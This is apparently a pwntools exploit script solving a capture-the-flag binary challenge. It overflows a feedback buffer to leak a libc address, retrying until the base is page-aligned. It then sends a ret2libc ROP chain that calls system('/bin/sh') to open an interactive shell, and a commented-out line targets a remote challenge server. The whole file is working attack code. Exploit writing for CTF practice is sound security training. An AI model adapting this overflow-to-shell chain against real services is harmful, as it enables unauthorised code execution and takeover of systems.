from pwn import *

exe = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe

while ( True ):
    p = process('./chall_patched')
    # p = remote('62.171.183.36', 30016)
    p.sendafter(b'Feedback: ', b'A' * 192 + b'\x08')

    p.recvuntil(b'  Ten    : ')
    leak_libc = u64(p.recv(6) + b'\x00\x00')
    log.success(f'Leak Libc : {hex(leak_libc)}')
    libc.address = leak_libc - 0x87eba
    log.success(f'Libc Base : {hex(libc.address)}')

    Is_libc = ( libc.address % 0x1000 == 0 )

    if Is_libc:
        break

    p.close()

binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.symbols['system']

payload = b'A' * 192
payload += p64(0xdeadbeef)
payload += p64(libc.address + 0x10f84b)
payload += p64(binsh)
payload += p64(libc.address + 0x28a92)
payload += p64(system)

p.sendafter(b'Xac nhan: ', payload)

p.interactive()
